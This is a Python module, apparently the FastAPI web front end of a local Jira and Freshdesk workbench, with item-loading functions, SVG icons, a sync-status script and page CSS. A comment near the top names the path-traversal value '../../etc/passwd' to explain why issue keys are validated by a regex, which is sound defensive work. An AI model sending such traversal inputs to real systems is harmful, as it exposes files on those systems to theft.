from __future__ import annotations

import contextlib
import asyncio
import html
import json
import os
import re
import signal
import tempfile
import threading
import uuid
from html.parser import HTMLParser
from pathlib import Path
from collections.abc import Callable
from time import monotonic
from types import FrameType
from contextvars import ContextVar
from typing import Any
from urllib.parse import parse_qs, quote, urlencode, urlparse

import uvicorn
from markdown_it import MarkdownIt
from fastapi import Depends, FastAPI, Form, HTTPException, Query, Request, Response
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse

from .assistant import ENGINES as ASSISTANT_ENGINES
from .assistant import ask_streaming as assistant_ask_streaming
from .config import ConfigError, WorkbenchConfig, save_view_defaults
from .issue import (
    IssueError,
    build_create_fields,
    create_issue,
    current_user_payload,
    fetch_current_user,
    fetch_issue_types,
)
from .metadata import (
    MetadataError,
    add_local_board,
    boards_path,
    component_name,
    delete_local_board,
    fetch_rank_field_id,
    is_project_read_only,
    load_assignees,
    load_boards,
    load_component_field_options,
    load_components,
    load_field_names,
    load_versions,
    move_issue_to_backlog,
    move_issue_to_board,
    normalize_components,
    normalize_versions,
    rank_issue_after,
    rank_issue_before,
    refresh_boards_api,
    set_board_active,
    set_component_archived,
    version_name,
    with_board_settings,
)
from .roadmap import Roadmap, RoadmapNode, board_rank_order, build_roadmap, item_versions, ordered_work
from .service import (
    LabelBulkEditResult,
    add_meta_component,
    add_meta_component_field_option,
    add_meta_version,
    api_client_from_config,
    archive_meta_version,
    bulk_edit_label,
    delete_meta_version,
    load_meta_boards,
    load_meta_components,
    load_meta_versions,
    release_meta_version,
    rename_meta_version,
    version_identifier,
)
from .shadow import (
    ShadowError,
    shadow_links,
    add_comment,
    all_draft_keys,
    create_draft,
    delete_comment,
    delete_shadow,
    discard_draft,
    edit_comment,
    field_value,
    is_local_comment_id,
    issue_path,
    load_draft,
    load_shadow,
    pending_description_corrections,
    push_shadows,
    refresh_local_issue_after_push,
    remove_local_comment,
    render_diff,
    set_field,
    set_status_change,
    undelete_comment,
    user_payload,
)
from .sync import (
    find_existing_issue,
    issue_project_key,
    read_json,
    write_json,
)
from .view import (
    VIRTUAL_ASSIGNED,
    load_issue,
    issue_hierarchy_level,
    VIRTUAL_NONE,
    ViewError,
    apply_shadow,
    archived_component_names,
    archived_version_names,
    as_dict,
    as_list,
    avatar_url,
    child_issues,
    comma_parts,
    comments_text,
    component_counts,
    display_component,
    display_name,
    distinct_field_values,
    editable_detail_fields,
    editable_field_value,
    encode_edit_value,
    filter_items,
    filtered_manifest_items,
    format_display_datetime,
    hierarchy_component,
    is_archived_version,
    issue_key_from_text,
    issue_link_groups,
    label_counts,
    last_changed_by,
    linked_freshdesk_ticket_ids,
    linked_jira_keys,
    list_comments,
    load_cached_boards,
    load_manifest_items,
    modified_issue_keys,
    observed_field_options,
    observed_status_category_map,
    normalize_swimlane,
    parent_options,
    pill_color,
    PRIORITY_RANK,
    resolved_by,
    selectable_field_options,
    SWIMLANE_MODES,
    swimlane_label,
    text_from_adf,
    version_options,
    sort_items_for_swimlane,
    group_subtasks_under_parents,
)

# Only ever used to validate a `key` path parameter (untrusted network input)
# before it reaches find_existing_issue's glob/direct-path lookup -- unlike
# every internal caller, which always passes an already-known-good key
# straight from a synced manifest, this one has to guard against a crafted
# value (e.g. "../../etc/passwd") trying to escape components_dir.
ISSUE_KEY_PATTERN = re.compile(r"^[A-Za-z][A-Za-z0-9]*-\d+$")


# --- Data layer: both the JSON API routes and the HTML GUI routes below
# call these directly, so the GUI never touches view.py/service.py itself --
# it only ever sees what the API layer already exposes (per the "one shared
# layer behind every interface" principle).


# load_manifest_items used to re-read and re-enrich every individual
# issue.json from scratch on every call -- multiple real seconds on a few
# thousand synced issues, which is why this used to be wrapped in a
# generation-counter + TTL cache. It's now backed by index.db (see db.py)
# and reads in well under a second even on a large real dataset, so the
# cache was removed rather than kept as a safety margin -- it was also a
# repeat source of real staleness bugs (any metadata mutation that forgot
# to bump manifest_generation, e.g. a fix-version rename, silently served
# stale data for up to its TTL). Revisit only if a future profile shows
# this call actually dominating a page's render time again.
def _freshdesk_indexed_items(jira_dir: Path, config: WorkbenchConfig) -> list[dict[str, Any]]:
    """Every configured Freshdesk source's indexed tickets, tagged
    item["source"] = <that source's slug> -- additive, since nothing
    existing reads or breaks on an extra dict key. Read straight from the
    SQL index (db.list_items), not through load_manifest_items/
    manifest.json (Jira-only) or _enrich_indexed_item (Jira-specific
    enrichment: fix-version name resolution, board membership from Jira's
    own board cache) -- Freshdesk items are already fully computed at sync
    time and have no board/version concept to enrich. Safe to append
    unconditionally to any Jira-sourced item list before filter_items runs:
    an empty boards list (Freshdesk items always have one) means a
    board-scoped view correctly excludes them via filter_items' own
    matches_board, with no special-casing needed here."""
    if not config.freshdesk_sources:
        return []
    from .db import list_items as _list_indexed_items

    items: list[dict[str, Any]] = []
    for freshdesk_source in config.freshdesk_sources:
        try:
            indexed = _list_indexed_items(jira_dir, source_slug=freshdesk_source.slug)
        except LookupError:
            # Configured but never synced yet -- no sources row exists.
            continue
        items.extend(dict(item, source=freshdesk_source.slug) for item in indexed)
    return items


def all_items(jira_dir: Path, config: WorkbenchConfig) -> list[dict[str, Any]]:
    """Every synced item, unfiltered -- raises ViewError if no Jira manifest
    AND no Freshdesk source is configured (a Freshdesk-only setup with no
    Jira sync yet is a real, if unusual, starting point). Shared by
    items_data (further filters this) and the GUI's filter panel (needs the
    full set to compute each field's available options/counts, independent
    of whatever's currently selected).

    Every item is tagged with a "source" key ("jira" or a configured
    Freshdesk source's slug) -- additive, since nothing existing reads or
    breaks on an extra dict key. Freshdesk items are read straight from the
    SQL index (db.list_items), not through load_manifest_items/manifest.json
    (which is Jira-only, see the "Freshdesk as a second source" plan) --
    they're already fully computed at sync time, so no further
    Jira-specific enrichment is needed."""
    try:
        jira_items = load_manifest_items(jira_dir, config.component_fields_by_project())
    except ViewError:
        if not config.freshdesk_sources:
            raise
        jira_items = []
    items = [dict(item, source="jira") for item in jira_items]
    items.extend(_freshdesk_indexed_items(jira_dir, config))
    return items


def items_data(
    jira_dir: Path,
    config: WorkbenchConfig,
    *,
    field_filters: dict[str, list[str]] | None = None,
    pattern: str | None = None,
    active: bool = True,
    board: str | None = None,
    board_scope: str | None = None,
) -> dict[str, Any]:
    items = all_items(jira_dir, config)
    filtered = filter_items(
        items,
        field_filters=field_filters or {},
        pattern=pattern,
        active=active,
        board=board,
        board_scope=board_scope,
    )
    return {"count": len(filtered), "items": filtered}


def item_detail_data(jira_dir: Path, key: str) -> dict[str, Any] | None:
    if not ISSUE_KEY_PATTERN.match(key):
        return None
    path = find_existing_issue(jira_dir / "components", key)
    if path is None:
        return None
    issue = read_json(path)
    if not isinstance(issue, dict):
        raise MetadataError(f"local issue file for {key} is invalid")
    shadow = load_shadow(jira_dir, key)
    effective = apply_shadow(issue, shadow) if shadow is not None else issue
    attachments_path = path.parent / "attachments.json"
    # The effective comment rows, staged adds/edits/deletes included -- the
    # same list the HTML detail page shows, so the API matches the shadowed
    # issue fields above instead of the raw synced comments.json.
    comments = list_comments(jira_dir, key, shadow)
    attachments = as_list(read_json(attachments_path)) if attachments_path.exists() else []
    return {"issue": effective, "comments": comments, "attachments": attachments}


FRESHDESK_KEY_PATTERN = re.compile(r"^FD-(\d+)$")


def freshdesk_ticket_detail_data(jira_dir: Path, key: str) -> dict[str, Any] | None:
    """The Freshdesk equivalent of item_detail_data -- reads the raw
    ticket.json/conversations.json directly rather than the flattened SQL
    row, same as Jira's own Detail page never uses the SQL row either (see
    the "Freshdesk as a second source" plan: the SQL index only needs to
    carry what the Items list filters/sorts on, not full ticket content)."""
    match = FRESHDESK_KEY_PATTERN.match(key)
    if match is None:
        return None
    from .freshdesk import find_existing_ticket, freshdesk_dir

    path = find_existing_ticket(freshdesk_dir(jira_dir), match.group(1))
    if path is None:
        return None
    ticket = read_json(path)
    if not isinstance(ticket, dict):
        raise MetadataError(f"local Freshdesk ticket file for {key} is invalid")
    conversations_path = path.parent / "conversations.json"
    conversations = as_list(read_json(conversations_path)) if conversations_path.exists() else []
    return {"ticket": ticket, "conversations": conversations}


def meta_versions_data(jira_dir: Path, config: WorkbenchConfig, project: str | None) -> list[dict[str, Any]]:
    return load_meta_versions(jira_dir, project, config.jira_url, config.jira_email, config.jira_api_token)


def meta_components_data(
    jira_dir: Path, config: WorkbenchConfig, project: str | None, component_field: str | None = None
) -> list[dict[str, Any]]:
    return load_meta_components(
        jira_dir,
        project,
        component_field or config.effective_component_field(project),
        config.jira_url,
        config.jira_email,
        config.jira_api_token,
    )


def meta_boards_data(
    jira_dir: Path, config: WorkbenchConfig, project: str | None, component_field: str | None = None
) -> list[dict[str, Any]]:
    return load_meta_boards(
        jira_dir,
        project,
        component_field or config.effective_component_field(project),
        config.jira_url,
        config.jira_email,
        config.jira_api_token,
    )


# --- GUI: minimal server-rendered HTML, read-only. Browse/filter/search
# items, item detail, and meta listings -- matching the TUI's read side
# only (no editing/pushing/creating/board-management from here). Plain
# f-string templates, matching this module's existing style, rather than
# adding a templating-engine dependency for a first read-only pass.


# Web icon set -- inline SVG glyphs echoing Jira's own issue-type/priority
# icon shapes and colors (a bug, a lightning bolt for Epic, a bookmark for
# Story, a checkbox for Task, a "child of" corner-arrow for Subtask; ranked
# chevrons for priority), rather than the plain single-width terminal glyphs
# the TUI uses or generic colored circles -- crisp at any size, no font/
# emoji-rendering dependency, styled via `color: currentColor` so one SVG
# works for every type/priority just by wrapping it in a colored span.
_BOLT_SVG = (
    '<svg viewBox="0 0 24 24" width="16" height="16" fill="currentColor">'
    '<path d="M14.615 1.595a.75.75 0 01.359.852L12.982 9.75h7.268a.75.75 0 01.548 1.262l-10.5 11.25a.75.75 0 '
    "01-1.272-.71l1.992-7.302H3.75a.75.75 0 01-.548-1.262l10.5-11.25a.75.75 0 01.913-.143z\"/></svg>"
)
_BOOKMARK_SVG = (
    '<svg viewBox="0 0 24 24" width="16" height="16" fill="currentColor">'
    '<path d="M6.32 2.577a49.255 49.255 0 0111.36 0c1.497.174 2.57 1.46 2.57 2.93V21a.75.75 0 01-1.152.633L12 '
    "18.113l-7.098 4.52A.75.75 0 013.75 21V5.507c0-1.47 1.073-2.756 2.57-2.93z\"/></svg>"
)
_CHECKBOX_SVG = (
    '<svg viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor" stroke-width="2" '
    'stroke-linecap="round" stroke-linejoin="round"><rect x="4" y="4" width="16" height="16" rx="3"/>'
    '<path d="M8 12.5l2.5 2.5L16 9"/></svg>'
)
_BUG_SVG = (
    '<svg viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor" stroke-width="2" '
    'stroke-linecap="round" stroke-linejoin="round"><rect x="8" y="8" width="8" height="10" rx="4"/>'
    '<path d="M12 8V5M9 5L7.5 3.5M15 5l1.5-1.5M4 12h4M16 12h4M5 17l3-2M19 17l-3-2M5 8l3 2M19 8l-3 2"/></svg>'
)
_SUBTASK_SVG = (
    '<svg viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor" stroke-width="2" '
    'stroke-linecap="round" stroke-linejoin="round"><path d="M6 4v6a4 4 0 004 4h8"/><path d="M14 10l4 4-4 4"/></svg>'
)
_CIRCLE_SVG = (
    '<svg viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor" stroke-width="2">'
    '<circle cx="12" cy="12" r="8"/></svg>'
)

TYPE_ICONS_SVG: dict[str, tuple[str, str]] = {
    "epic": (_BOLT_SVG, "#8B5CF6"),
    "story": (_BOOKMARK_SVG, "#22C55E"),
    "task": (_CHECKBOX_SVG, "#3B82F6"),
    "bug": (_BUG_SVG, "#EF4444"),
    "sub-task": (_SUBTASK_SVG, "#06B6D4"),
    "subtask": (_SUBTASK_SVG, "#06B6D4"),
}
DEFAULT_TYPE_ICON_SVG: tuple[str, str] = (_CIRCLE_SVG, "#94A3B8")

# Single/double chevrons, ranked red (highest) to green (lowest) -- same
# shape Jira's own priority icons use, "=" for Medium as a neutral baseline
# rather than a color on the urgency gradient.
_CHEVRON_UP_SVG = (
    '<svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2.5" '
    'stroke-linecap="round" stroke-linejoin="round"><path d="M4 13l6-6 6 6"/></svg>'
)
_CHEVRON_UP_UP_SVG = (
    '<svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2.5" '
    'stroke-linecap="round" stroke-linejoin="round"><path d="M4 16l6-6 6 6M4 10l6-6 6 6"/></svg>'
)
_CHEVRON_DOWN_SVG = (
    '<svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2.5" '
    'stroke-linecap="round" stroke-linejoin="round"><path d="M4 7l6 6 6-6"/></svg>'
)
_CHEVRON_DOWN_DOWN_SVG = (
    '<svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2.5" '
    'stroke-linecap="round" stroke-linejoin="round"><path d="M4 4l6 6 6-6M4 10l6 6 6-6"/></svg>'
)
_EQUALS_SVG = (
    '<svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2.5" '
    'stroke-linecap="round"><path d="M4 8h12M4 12h12"/></svg>'
)

PRIORITY_ICONS_SVG: dict[str, tuple[str, str]] = {
    "highest": (_CHEVRON_UP_UP_SVG, "#EF4444"),
    "high": (_CHEVRON_UP_SVG, "#F59E0B"),
    "medium": (_EQUALS_SVG, "#94A3B8"),
    "low": (_CHEVRON_DOWN_SVG, "#06B6D4"),
    "lowest": (_CHEVRON_DOWN_DOWN_SVG, "#22C55E"),
}

# Used only for the Parent dropdown's option text (e.g. "⚡ SAT-100 ..."
# instead of "Epic: SAT-100 ...") -- Type/Priority themselves use the real
# colored SVG icons beside their <select> instead (see _type_icon_cell/
# _priority_icon_cell below), to stay visually consistent with the Items
# list table's own icons rather than introducing a second, different-
# looking icon language just because a plain <option> can't render SVG.
TYPE_EMOJI: dict[str, str] = {
    "epic": "⚡",
    "story": "🔖",
    "task": "✅",
    "bug": "🐛",
    "sub-task": "↳",
    "subtask": "↳",
}
DEFAULT_TYPE_EMOJI = "◯"


def _type_icon_cell(name: str) -> str:
    key = name.strip().lower() if name else ""
    svg, color = TYPE_ICONS_SVG.get(key, DEFAULT_TYPE_ICON_SVG)
    title = html.escape(name) if name else "Unknown type"
    return f'<span style="color: {color}" title="{title}">{svg}</span>'


NO_PRIORITY_ICON_HTML = '<span style="opacity: .4">—</span>'


def _priority_icon_cell(name: str) -> str:
    # A genuinely unset priority (some issue types don't have the field at
    # all) is real Jira data, not a rendering bug -- shown as an explicit
    # muted dash with its own tooltip so it reads as "none", never as a
    # missing/broken icon, and is visually distinct from an actual Medium
    # priority's own icon.
    if not name:
        return '<span style="opacity: .4" title="No priority set">—</span>'
    key = name.strip().lower()
    svg, color = PRIORITY_ICONS_SVG.get(key, DEFAULT_TYPE_ICON_SVG)
    return f'<span style="color: {color}" title="{html.escape(name)}">{svg}</span>'


def _goto_section(form_wrapped: bool) -> str:
    """A "Goto: <key> [Go]" box in the sidebar of every page -- for jumping
    straight to a specific issue's Detail page even when it isn't part of
    whatever filter (or no filter at all) the current page happens to show.
    Submits GET /goto?goto_key=... , which resolves/validates the key and
    redirects to /items/{KEY}.

    Can't just always wrap itself in its own <form> -- most pages now use
    form_wrapped=False (their own body has independent per-field POST
    forms), but the couple that still don't (New Issue, the project-less
    Meta picker) wrap their *entire* body in one <form method="get">
    already, and nesting a second <form> inside that would be invalid
    HTML. So: own small form when the page has no outer one, or a plain
    input + a formaction-overridden submit button riding along on the
    outer form when it does -- the same override trick this app already
    uses for the New Issue page's "Create issue" button.
    """
    if form_wrapped:
        return """
        <div class="sidebar-section">
          <label for="sidebar-goto">Goto</label>
          <input type="text" name="goto_key" id="sidebar-goto" placeholder="e.g. PROJ-123">
          <button type="submit" formaction="/goto" formmethod="get">Go</button>
        </div>
        """
    return """
    <form method="get" action="/goto" class="sidebar-section">
      <label for="sidebar-goto">Goto</label>
      <input type="text" name="goto_key" id="sidebar-goto" placeholder="e.g. PROJ-123">
      <button type="submit">Go</button>
    </form>
    """


# True only while handling a request of an app created with background_sync
# (serve --watch) -- page() renders the status chip and its script just then,
# so pages served without --watch stay script-free where they were before.
_sync_status_enabled: ContextVar[bool] = ContextVar("jira_wb_sync_status_enabled", default=False)

SYNC_STATUS_SCRIPT = """
<script>
// serve --watch status chip (see watch.py). Polls /api/sync/status, which
// deliberately doesn't count as UI activity, so an open-but-unused tab
// still lets the background sync pause. Never reloads on its own -- that
// could throw away an edit in progress -- just offers a reload link.
(function () {
  var el = document.getElementById('sync-status');
  if (!el || !window.fetch) return;
  var baseline = null;
  function ago(seconds) {
    if (seconds == null) return 'never';
    if (seconds < 60) return 'just now';
    if (seconds < 3600) return Math.floor(seconds / 60) + 'm ago';
    return Math.floor(seconds / 3600) + 'h ago';
  }
  function render(s) {
    if (baseline === null) baseline = s.changesTotal;
    var fresh = s.changesTotal - baseline;
    var text;
    if (s.state === 'running') text = 'syncing\u2026';
    else if (s.state === 'paused') text = 'sync paused (idle)';
    else if (s.state === 'backoff') text = 'sync failed, retrying';
    else text = 'synced ' + ago(s.lastSuccessAgeSeconds);
    el.className = 'sync-status' + (s.state === 'backoff' ? ' sync-error' : '');
    el.title = s.error || (s.lastKind ? 'last ' + s.lastKind + ' refresh ' + (s.lastSuccessAt || '') : '');
    el.textContent = text;
    if (fresh > 0) {
      var link = document.createElement('a');
      link.href = '#';
      link.textContent = ' \u00b7 ' + fresh + ' updated, reload';
      link.onclick = function (e) { e.preventDefault(); location.reload(); };
      el.appendChild(link);
    }
    el.hidden = false;
  }
  function poll() {
    fetch('/api/sync/status').then(function (r) { return r.json(); }).then(function (s) {
      if (!s.enabled) return;
      render(s);
      setTimeout(poll, 30000);
    }).catch(function () { setTimeout(poll, 60000); });
  }
  poll();
})();
</script>
"""


def page(
    body: str,
    *,
    title: str = "Jira Workbench",
    sidebar_extra: str = "",
    active_nav: str = "items",
    form_wrapped: bool = True,
) -> str:
    # One <form> per page, owned here, so every page (items/meta) shares
    # the exact same sidebar chrome without ever nesting a second <form>
    # inside it (invalid HTML) -- omitting `action` means it submits back
    # to whatever path it's rendered on, which is already correct for each
    # page (items' own filter fields resubmit to "/", meta's project field
    # resubmits to its own section path), no per-page action needed.
    #
    # `form_wrapped=False` (Detail page only) swaps that single outer
    # <form> for a plain <div> instead: Detail's sidebar has no GET fields
    # needing a shared submit (sidebar_extra defaults to "" there), and its
    # body needs many independent small <form method="post"> blocks (one
    # per editable field, one per comment, revert/push) -- HTML forbids
    # nesting a <form> inside another <form>, so those would be silently
    # broken by browsers if the outer wrapper stayed a <form> too.
    wrapper_tag = "form" if form_wrapped else "div"
    wrapper_open = '<form method="get" class="layout">' if form_wrapped else '<div class="layout">'

    def nav_link(href: str, key: str, label: str) -> str:
        css_class = ' class="active"' if key == active_nav else ""
        return f'<a href="{href}"{css_class}>{label}</a>'

    return f"""<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>{html.escape(title)}</title>
  <style>
    :root {{ color-scheme: light dark; font-family: system-ui, sans-serif; }}
    html, body {{ height: 100%; }}
    body {{ margin: 0; line-height: 1.4; overflow: hidden; }}
    header {{ margin-bottom: 24px; }}
    input, select {{ padding: 6px 8px; }}
    button {{ padding: 6px 10px; }}
    .button-link {{
      display: inline-block; padding: 6px 10px; border: 1px solid #8885; border-radius: 4px;
      text-decoration: none; color: inherit; background: ButtonFace;
    }}
    table {{ width: 100%; border-collapse: collapse; }}
    th, td {{ border-bottom: 1px solid #9995; padding: 8px; text-align: left; vertical-align: top; }}
    /* Meta > Versions/Components/Boards/Labels (see _versions_rows et al)
    -- every row looks the same otherwise (just a thin border between
    them), which makes it easy to misclick an action button (Archive,
    Delete, ...) on the row above or below the one you meant, especially
    once a table runs to dozens of rows. Alternating shading gives each
    row's own action buttons a clearly bounded strip to land in. */
    .meta-table tbody tr:nth-child(even) {{ background: #8881; }}
    /* z-index -- position: sticky alone doesn't guarantee this paints
    above the tbody rows that scroll underneath it: with no z-index, a
    sticky element and its later DOM siblings sit at the same stacking
    level, so once a row scrolls up to the same screen position as the
    "stuck" header, paint order (not sticky-ness) decides who's on top --
    and later-in-DOM tbody rows would win, making the header look like it
    scrolled *under* the list instead of staying above it. Deliberately
    lower than the sidebar filter's own open .checklist popup (z-index 10)
    and the icon-select-menu popup (z-index 20) -- this only needs to beat
    plain, unpositioned body rows (stacking level 0); it must still lose
    to any real dropdown that happens to open near the same screen
    position while scrolled, or the header would wrongly paint over it. */
    th {{ position: sticky; top: 0; z-index: 1; background: Canvas; }}
    /* A fixed grid (via the <colgroup> widths above), not the browser's
    default content-based sizing -- on a wide screen, auto-sizing was
    handing the Status/Component/Assignee dropdowns (each width: 100% of
    their own td, see .row-field-cell below) way more room than they
    need, at Summary's expense (the one column that actually benefits
    from extra width). The narrow columns stay a fixed, comfortable size;
    Summary (the only <col> left with no explicit width) absorbs
    whatever's left over. */
    .items-table {{ table-layout: fixed; }}
    /* :not(.pill-select-cell) -- every editable field's own open dropdown
    (an absolutely-positioned div, not a native <select>) is a child of its
    td and escapes the td's box on purpose; clipping every td's overflow
    indiscriminately clipped that open menu right along with any long text,
    making it look like the dropdown vanished behind the next row.
    :has(.pill-select-menu) -- Status/Component/Fix Versions' own dropdowns
    live in a .pill-select-row-cell, not .pill-select-cell (they need the
    wider, roomier trigger those get, not the compact icon-only one) --
    same clipped-menu bug as above would otherwise recur there
    specifically. */
    .items-table td:not(.pill-select-cell):not(:has(.pill-select-menu)) {{ overflow: hidden; }}
    pre {{ overflow: auto; padding: 12px; background: #8882; white-space: pre-wrap; }}
    a {{ color: LinkText; }}
    .filters {{ display: flex; flex-wrap: wrap; gap: 8px; align-items: center; margin-bottom: 16px; }}
    /* The Items list's bulk-edit bar (see _bulk_edit_bar_html) -- one
    field dropdown + whichever one value control matches it (see
    .bulk-edit-value/jiraWbBulkFieldChanged) + one Apply button, all
    posting to the one shared #bulk-edit-form every row's own bulk-select
    checkbox submits into via form="..." (see BULK_EDIT_FORM_ID). Hidden
    by default -- nothing is selected on a fresh page load, so a bar full
    of controls with nothing to act on is just clutter -- revealed by
    jiraWbBulkUpdateCount the moment a row's checkbox is actually checked. */
    .bulk-edit-bar {{
      display: none; flex-wrap: wrap; gap: 14px; align-items: center; margin-bottom: 12px;
      padding: 8px 10px; border: 1px solid #8885; border-radius: 6px; background: #8881;
    }}
    .bulk-edit-bar.bulk-edit-bar-visible {{ display: flex; }}
    #bulk-select-count {{ font-weight: 600; opacity: 0.8; }}
    .bulk-edit-value {{ display: flex; align-items: center; gap: 4px; }}
    .pill {{ display: inline-block; padding: 1px 8px; border-radius: 10px; background: #8883; margin-right: 4px; }}
    .filter-field {{ position: relative; display: inline-block; }}
    .filter-field summary {{
      list-style: none; cursor: pointer; padding: 6px 10px; border: 1px solid #8885; border-radius: 6px;
      user-select: none;
    }}
    .filter-field summary::-webkit-details-marker {{ display: none; }}
    .filter-field[open] summary {{ border-color: LinkText; }}
    .filter-field .badge {{
      display: inline-block; min-width: 1.2em; padding: 0 5px; margin-left: 6px; border-radius: 8px;
      background: LinkText; color: Canvas; font-size: 0.8em; text-align: center;
    }}
    .checklist {{
      position: absolute; top: 100%; left: 0; z-index: 10; margin-top: 4px; padding: 8px;
      background: Canvas; border: 1px solid #8885; border-radius: 6px; box-shadow: 0 4px 12px #0004;
      max-height: 260px; overflow-y: auto; min-width: 220px;
    }}
    .checkbox-row {{ display: flex; align-items: center; gap: 6px; padding: 3px 4px; white-space: nowrap; cursor: pointer; }}
    .checkbox-row .count {{ margin-left: auto; opacity: 0.6; font-size: 0.85em; padding-left: 12px; }}
    .clear-field-link {{
      display: block; padding: 3px 4px 8px; font-size: 0.85em; border-bottom: 1px solid #8885; margin-bottom: 4px;
    }}
    /* .layout is pinned to the viewport height (not just min-height) so it
    never grows past the screen -- .sidebar and .content each scroll their
    own overflow independently instead of the whole page scrolling as one,
    which used to carry the nav out of view along with long content. */
    .layout {{ display: flex; align-items: stretch; gap: 0; height: 100vh; }}
    .content {{ flex: 1 1 auto; min-width: 0; padding: 24px; overflow-y: auto; height: 100%; box-sizing: border-box; }}
    /* Sidebar-collapse checkbox hack -- toggles the whole pane down to a
    thin strip, no JavaScript. Must be a sibling of .layout (not nested
    inside it) for the ~ selector below to reach .sidebar. */
    #sidebar-collapsed {{ display: none; }}
    .sidebar {{
      flex: 0 0 auto; width: 220px; min-width: 160px; max-width: 480px; box-sizing: border-box;
      resize: horizontal; overflow-y: auto; overflow-x: hidden; height: 100%;
      border-right: 1px solid #8885; padding: 12px;
      transition: width 0.15s ease;
    }}
    .sidebar-toggle {{
      display: block; cursor: pointer; user-select: none; font-size: 1.1em; padding: 4px 0 16px;
    }}
    #sidebar-collapsed:checked ~ .layout .sidebar {{
      width: 40px !important; min-width: 40px; resize: none; overflow: hidden; padding: 12px 8px;
    }}
    #sidebar-collapsed:checked ~ .layout .sidebar-inner {{ display: none; }}
    .sidebar-nav {{ display: flex; flex-direction: column; gap: 2px; margin-bottom: 16px; }}
    .sidebar-nav a {{ padding: 6px 8px; border-radius: 6px; text-decoration: none; }}
    .sidebar-nav a.active {{ background: LinkText; color: Canvas; }}
    .sidebar-section {{ display: flex; flex-direction: column; gap: 4px; margin-bottom: 12px; }}
    .sidebar-section label {{ font-size: 0.85em; opacity: 0.75; }}
    .sidebar-section select {{ width: 100%; }}
    .sidebar-section input[type="text"] {{ width: 100%; box-sizing: border-box; }}
    /* Item Detail page: a compact "Details" grid (Type/Status/Priority/...)
    instead of one full-width table row per field -- several small fields
    side by side reads the way Jira's own detail panel does, and stops the
    page scrolling forever for fields that only need a few words. */
    .detail-summary {{ display: flex; align-items: center; gap: 6px; }}
    .detail-summary form {{ flex: 1 1 auto; min-width: 0; }}
    .detail-summary input {{ font-size: 1.2em; font-weight: 600; padding: 6px 8px; }}
    .detail-fields {{
      display: grid; grid-template-columns: repeat(auto-fill, minmax(160px, 1fr));
      gap: 4px 20px; margin: 16px 0;
    }}
    .detail-field label, .detail-field-full label {{
      display: block; font-size: 0.75em; opacity: 0.65; margin-bottom: 2px;
      text-transform: uppercase; letter-spacing: 0.02em;
    }}
    .detail-field select, .detail-field input[type="text"] {{ width: 100%; box-sizing: border-box; }}
    .detail-field-full {{ margin-bottom: 16px; }}
    .detail-field-full input[type="text"] {{ width: 100%; box-sizing: border-box; }}
    /* An Epic's own children (see render_item_detail_page's child_issues
    call) -- a plain list, not a grid cell, since it can run to dozens of
    rows for a big Epic. */
    .detail-children {{ list-style: none; margin: 0; padding: 0; }}
    .detail-children li {{ padding: 3px 0; }}
    .child-status {{ opacity: 0.6; font-size: 0.9em; }}
    /* A field present in the local shadow (i.e. edited but not yet pushed)
    gets a small colored accent -- otherwise there's no way to tell "this
    differs from Jira" apart from "this is just what Jira already has"
    without opening the Local diff details below. */
    .detail-field.modified, .detail-field-full.modified,
    .detail-summary.modified, .detail-description.modified {{
      border-left: 3px solid #2563eb; padding-left: 8px; margin-left: -11px;
    }}
    /* Rendered Markdown from an Assistant answer (see
    _render_assistant_answer) -- browser defaults handle paragraph/heading
    spacing fine on their own; only the bits that'd otherwise look broken
    in this app's own compact styling need a rule. */
    .assistant-turn {{ margin-bottom: 24px; padding-bottom: 16px; border-bottom: 1px solid #8883; }}
    .assistant-answer ul, .assistant-answer ol {{ padding-left: 1.5em; }}
    .assistant-answer li {{ margin: 2px 0; }}
    .assistant-answer code {{ background: #8882; padding: 1px 4px; border-radius: 3px; }}
    .assistant-answer pre {{ background: #8882; padding: 8px 12px; border-radius: 4px; overflow-x: auto; }}
    .assistant-answer pre code {{ background: none; padding: 0; }}
    .assistant-answer blockquote {{ margin: 8px 0; padding-left: 12px; border-left: 3px solid #8885; opacity: 0.85; }}
    .assistant-answer hr {{ border: none; border-top: 1px solid #8885; margin: 16px 0; }}
    .modified-badge {{ color: #2563eb; font-size: 0.9em; cursor: default; }}
    .local-changes-bar {{ display: flex; align-items: center; gap: 10px; margin: 8px 0; }}
    .local-diff {{ flex: 1 1 auto; min-width: 0; }}
    .local-diff summary {{ cursor: pointer; font-size: 0.85em; opacity: 0.8; }}
    .local-diff pre {{ margin-top: 6px; }}
    /* A fixed grid layout plus explicit column shares -- each modified
    issue gets its own separate diff grid (so one long value in one issue
    can't widen every other issue's columns too), but left to size itself
    from only its own content, the browser put "Before"/"After" at a
    different x position per issue. Explicit shares make every one of
    these line up the same way regardless of its own content. */
    .diff-table {{ width: 100%; margin: 8px 0 16px; border-collapse: collapse; table-layout: fixed; }}
    .diff-table th, .diff-table td {{
      padding: 4px 8px; text-align: left; border-bottom: 1px solid #8883; overflow-wrap: break-word;
    }}
    .diff-table th:first-child, .diff-table td:first-child {{ width: 20%; }}
    .diff-table th:not(:first-child), .diff-table td:not(:first-child) {{ width: 40%; }}
    .diff-table thead th {{ font-size: 0.8em; opacity: 0.7; font-weight: 600; position: static; background: none; }}
    .diff-table tbody th {{ font-weight: 600; white-space: nowrap; }}
    .diff-before {{ color: #b91c1c; text-decoration: line-through; opacity: 0.8; }}
    .diff-after {{ color: #15803d; font-weight: 600; }}
    .btn {{
      padding: 4px 12px; font-size: 0.85em; font-weight: 600; border-radius: 4px;
      border: 1px solid transparent; cursor: pointer; white-space: nowrap;
    }}
    .btn-danger {{ background: #dc2626; border-color: #dc2626; color: #fff; }}
    .btn-danger:hover {{ background: #b91c1c; }}
    .btn-primary {{ background: #2563eb; border-color: #2563eb; color: #fff; }}
    .btn-primary:hover {{ background: #1d4ed8; }}
    /* Custom icon dropdown (Type/Priority on the Detail page) -- a real
